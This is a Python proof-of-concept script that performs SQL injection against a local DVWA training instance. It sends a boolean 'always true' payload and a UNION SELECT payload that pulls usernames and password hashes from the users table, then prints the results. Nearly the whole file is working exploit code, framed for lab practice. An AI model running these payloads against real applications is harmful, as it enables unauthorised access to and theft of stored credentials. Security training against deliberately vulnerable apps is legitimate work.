#!/usr/bin/env python3
"""
sqli_test.py — SQL Injection PoC against DVWA (Low security level)

Demonstrates classic authentication-bypass-style and UNION-based SQLi
against DVWA's own seeded 'users' table. For use against a local DVWA
instance only.

Usage:
    python sqli_test.py --url http://localhost --cookie "PHPSESSID=xxxx; security=low"
"""

import argparse
import requests


def test_boolean_bypass(base_url: str, cookies: dict) -> dict:
    """Classic 'always true' payload — should return all users instead of one."""
    url = f"{base_url}/vulnerabilities/sqli/"
    payload = "1' OR '1'='1"
    resp = requests.get(url, params={"id": payload, "Submit": "Submit"}, cookies=cookies)

    # DVWA shows each result in a "First name:" block — count occurrences
    match_count = resp.text.count("First name:")
    return {
        "test": "boolean-based bypass",
        "payload": payload,
        "records_returned": match_count,
        "vulnerable": match_count > 1,
    }


def test_union_extraction(base_url: str, cookies: dict) -> dict:
    """UNION-based extraction of DVWA's own dummy users table."""
    url = f"{base_url}/vulnerabilities/sqli/"
    payload = "1' UNION SELECT user, password FROM users -- -"
    resp = requests.get(url, params={"id": payload, "Submit": "Submit"}, cookies=cookies)

    return {
        "test": "UNION-based extraction",
        "payload": payload,
        "response_snippet": resp.text[resp.text.find("First name:"):resp.text.find("First name:") + 500]
        if "First name:" in resp.text else "(no match found — try Medium/High bypass technique)",
    }


def main():
    parser = argparse.ArgumentParser(description="SQLi PoC against DVWA")
    parser.add_argument("--url", required=True, help="Base DVWA URL, e.g. http://localhost")
    parser.add_argument("--cookie", required=True, help='Cookie header, e.g. "PHPSESSID=xxxx; security=low"')
    args = parser.parse_args()

    cookies = dict(item.split("=", 1) for item in args.cookie.split("; "))

    print(f"[*] Testing SQL Injection against {args.url}\n")

    result1 = test_boolean_bypass(args.url, cookies)
    print(f"[Boolean bypass] payload: {result1['payload']}")
    print(f"    Records returned: {result1['records_returned']} "
          f"({'VULNERABLE' if result1['vulnerable'] else 'not indicated'})\n")

    result2 = test_union_extraction(args.url, cookies)
    print(f"[UNION extraction] payload: {result2['payload']}")
    print(f"    Response snippet:\n{result2['response_snippet']}\n")


if __name__ == "__main__":
    main()
